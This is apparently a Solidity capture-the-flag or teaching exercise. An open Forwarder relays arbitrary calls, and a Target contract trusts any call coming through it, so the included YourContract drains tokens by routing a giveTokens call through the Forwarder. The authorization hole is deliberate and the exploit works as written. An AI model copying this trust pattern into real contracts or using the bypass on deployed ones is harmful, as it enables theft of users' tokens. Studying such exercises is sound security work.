// SPDX-License-Identifier: AGPL-3.0-or-later
pragma solidity 0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Address} from "@openzeppelin/contracts/utils/Address.sol";


contract YourContract {    
    function main(address target, address forwarder) public {
        /*
           1.abi.encodeWithSignature: Creates the 4-byte selector for 
             giveTokens(address) followed by the ABI-encoded address 
             of YourContract.

           2.Forwarder.forward: Receives this data and executes target.
             functionCall(data), which performs a low-level call to the Target contract.

           3.Authorization: Inside Target.giveTokens, the msg.sender 
             will be the Forwarder contract address, passing the 
             require(msg.sender == forwarder) check.

           4.Token Transfer: The Target contract then transfers 100 tokens 
             to (the address(this) of YourContract)
        */
        bytes memory callData = abi.encodeWithSignature("giveTokens(address)", address(this));

        Forwarder(forwarder).forward(target, callData);
    }
}

contract Forwarder {
    using Address for address;

    function forward(address target, bytes calldata data) public {
        target.functionCall(data);
    }
}

contract Target {
    IERC20 token;
    address forwarder;

    constructor(address _token, address _forwarder) {
        token = IERC20(_token);
        forwarder = _forwarder;
    }

    function giveTokens(address to) public {
        require(token.balanceOf(address(this)) >= 100, "Not enough tokens");
        require(msg.sender == forwarder, "Not authorized");
        token.transfer(to, 100);
    }
}